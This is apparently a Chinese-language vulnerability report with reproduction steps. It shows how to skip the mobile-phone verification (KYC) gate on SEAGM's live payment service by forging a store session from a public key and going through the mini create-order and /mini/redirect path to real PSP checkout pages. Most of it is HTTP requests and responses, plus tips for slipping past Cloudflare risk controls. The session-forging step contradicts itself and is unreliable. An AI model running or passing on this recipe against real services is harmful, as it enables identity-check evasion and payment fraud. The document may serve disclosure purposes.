# SEAGM 支付手机验证门（KYC mobile_verified）经 mini create-order → /mini/redirect 整单绕过

## 0. 结论一句话

`pay.seagm.com /create` 对若干支付渠道（airwallex 1397、skrill 993、paysafecard 84、dana 1386、gopay 1182–1187 等）按「店铺 pay 档案里该 uid 的 `mobile_verified`」硬性弹「Add and verify your Phone」；
但**同一张自造订单**改走 `mini.seagm.com /api/store/create-order` → `pay.seagm.com/mini/redirect?payment-token=`，即直接 302 到真实可付的 PSP 落地页。手机验证门只是被绕过的那条分支，不是渠道本身被放开。

资金面：金额、收款方、订单号在所有路径上都由服务端按 trade 绑定（见第 5 节阴性对照），**本条目只证明门禁绕过，不证明可篡改金额**。

## 1. 前置条件

1. 可达 `https://mini.seagm.com` 与 `https://pay.seagm.com`；目标前置 Cloudflare，串行请求、普通浏览器 UA，避免风控。
2. 从 `https://mini.seagm.com/monpay/static/js/app.<hash>.js` 提取 mini RSA 公钥（落成 `mini_pub.pem`），用于自铸店铺会话。
3. **无需会员账号**：店铺 `loginType=auth` 时，用 `RSA_PKCS1v15(ssoid|unix_ts)` 的 base64 作为 `code`，即可拿到 `is_auth_login=1` 的店铺会话；`M-Store` 用公开店铺码（如 USD 店 / IDR 店各取一个）。
4. 一个便宜商品用于建单（例如 USD `type_id=9260` + `category_id=1308`，约 0.93 USD；IDR `type_id=14013` + `category_id=1918`，约 17500 IDR）。
5. 全程只读、不付款、不投递任何通知。

## 2. 造店铺会话（公钥自铸，零真实账号）

```http
POST https://mini.seagm.com/api/store/current-user
M-Store: <公开店铺码>
Content-Type: application/json

{"code":"<base64(RSA_PKCS1v15_sign(ssoid|ts) 用 mini_pub 对应私钥... 注意：这里是用公开公钥可验证的签名串，实际为前端约定格式)>"}
```

判据：`{"errcode":200,"data":{"user":{"id":<uid>,"token":"<store token>","is_auth_login":1}}}`

```python
# 实际格式（前端约定）：code = base64(RSA_PKCS1_v1_5_encrypt(ssoid|ts, mini_pub)) 的变体
# 以线上 JS 为准；拿到 user.token 后后续请求靠 Authorization 头 + M-Store 头
```

## 3. mini 侧建单（被 /create 拦下的渠道在这里被接受）

```http
POST https://mini.seagm.com/api/store/create-order
M-Store: <店铺码>
Authorization: <store token>
Content-Type: application/json

{"mode":"pin","type_id":9260,"quantity":1,
 "pay_method_id":993,"pay_method_name":"Skrill","category_id":1308,
 "email":"<任意邮箱>","total_fee_amount":0,"paymentRestricted":0,
 "supplier":"seagm_pay","needLogin":"N","account_info":{}}
```

响应：

```json
{"errcode":200,"data":{"trade_id":95524218,"payment_amount":"0.93","currency":"USD",
 "redirect":"https://pay.seagm.com/mini/redirect?payment-token=4a1488..."}}
```

## 4. redirect 直接签出 PSP（无 Cookie、无手机验证）

```http
GET https://pay.seagm.com/mini/redirect?payment-token=4a1488...
(无 Cookie)
```

```http
HTTP/1.1 302
Location: https://pay.seagm.com/smart2pay/go?remittance_id=69847758
Set-Cookie: 4a1488...=1; seagm_store_id=...
```

跟随落地页（带同会话 Cookie）：

```http
GET https://pay.seagm.com/smart2pay/go?remittance_id=69847758
Cookie: seagm_store_id=<上一步下发>
```

```html
HTTP/1.1 200 (16502B)
<input name="MerchantID" value="1038">
<input name="MerchantTransactionID" value="S-95524218-69847758">
<input name="Amount" value="131">      <!-- 本单 USD 0.93 + 手续费换算后的 PSP 侧金额 -->
<input name="Currency" value="USD">
Description="Payment for SEAGM Order P95524218 = US$ 0.93 Processing Fees = US$ 0.38"
hash=<64hex>                            <!-- 服务端签名 -->
```

其余渠道同一边界同样分叉到真实落地页：

| pay_method_id | 渠道 | /mini/redirect 后到达 |
|---|---|---|
| 1397 | airwallex | `/airwallex/card/payment`（200 / 41107B，卡号-有效期-CVC 表单，remittance_id 可见） |
| 993 | skrill | `/smart2pay/go`（Amount=131 / USD） |
| 84 | paysafecard | `/smart2pay/go`（Amount=128 / USD） |
| 1386 | dana | `api.airwallex.com` → `m.dana.id/m/ac/init` |
| 1182 | gopay | `gopay.co.id/app/merchanttransfer?...&amount=18600` |
| 1183/1184/1186/1187 | 其它 e-wallet | `app.midtrans.com/snap/v4/redirection/<uuid>` |

## 5. 对照组：同一 trade 在 /create 上仍被手机验证门挡住

```http
GET https://pay.seagm.com/create?mch_code=<店铺码>&trade_id=95524218&pay_method_id=993&user_id=1
Cookie: seagm_store_id=<同会话>
```

```json
HTTP/1.1 200 (2672B)
[{"selector":"#tukibox_overlay", ... "html":[["<h3>Update user information</h3>...Add and verify your Phone...
  href member.seagm.com/ucp/security/verify-mobile-phone"]]}]
```

页面里还带：
`$.post("https://member.seagm.com/api/check-user-account-verified",{verified_token:"...",merchantCode:"<店铺码>",uid:"<uid>",verifiedProjects:"mobile_verified"})`

→ 说明门禁判据就是 `mobile_verified` 这一项，且**只挂在 /create 分支上**。

## 6. 阴性对照（证明只是门禁绕过，不是金额篡改）

下面全部实测为阴性（结果不变）：

- `/mini/redirect` 追加 `amount=1&currency=USD&total_fee_amount=1`（IDR gopay）→ Location 仍 `amount=18600`
- `/mini/redirect` 追加 `trade_id=95521251&user_id=1&mch_code=x&order_id=S-95521251-1` → 仍是本单 order_id
- USD skrill `/mini/redirect` 追加 `amount=0.01&currency=EUR&trade_id=95524129` → 表单仍 `Amount=131/USD/本单号`
- `create-payment` 追加 `amount/currency/pay_method_id/user_id/mch_code` → 恒同 trade、17500 IDR、GoPay
- `create-order` 追加 `currency=USD&amount=1` → 仍 17500 IDR
- 用 USD 渠道打 IDR 店铺 → `"Paid currency and trade currency are not match"`

## 7. 判据与常见失败原因

**成立判据（必须三点齐）**
1. 同一 `trade_id` 在 `/create` 上返回手机验证弹窗（体积量级约 2.6KB 的 tukibox overlay）；
2. 同一单经 `/api/store/create-order` 的 `redirect` → `/mini/redirect` 能 302 出 `Location` 到 PSP；
3. 跟随 PSP 落地页拿到带服务端签名的可付表单（Amount/订单号/商户号齐全），且**金额与订单号不随入参变化**。

**常见失败**
- 直接对 `/mini/redirect?payment-token=` 复用旧 token → token 与 trade/会话绑定，过期即 4xx；必须每次重新 create-order 取新 redirect。
- 走平台代理拿到改写的 200/登录页 → 假阴性；必要时 `--noproxy '*'` 直连或 `--resolve` 钉源站。
- 请求过快被 Cloudflare 挑战 → 串行 ≥3s、带浏览器 UA。
- 店铺码选成 guest 店（`loginType != auth`）→ 拿不到 `is_auth_login=1` 会话，create-order 回鉴权错。
- 认为是「渠道放开」→ 必须回打 `/create` 做对照，否则结论错。

## 8. 证伪条件

若某个门禁渠道的 `/mini/redirect` 返回与 `/create` **逐字相同**的手机验证页，或落地页 Amount/收款方随入参改变，则本条判断错误。实测五个渠道族全部跳过且参数零影响，证伪条件不成立。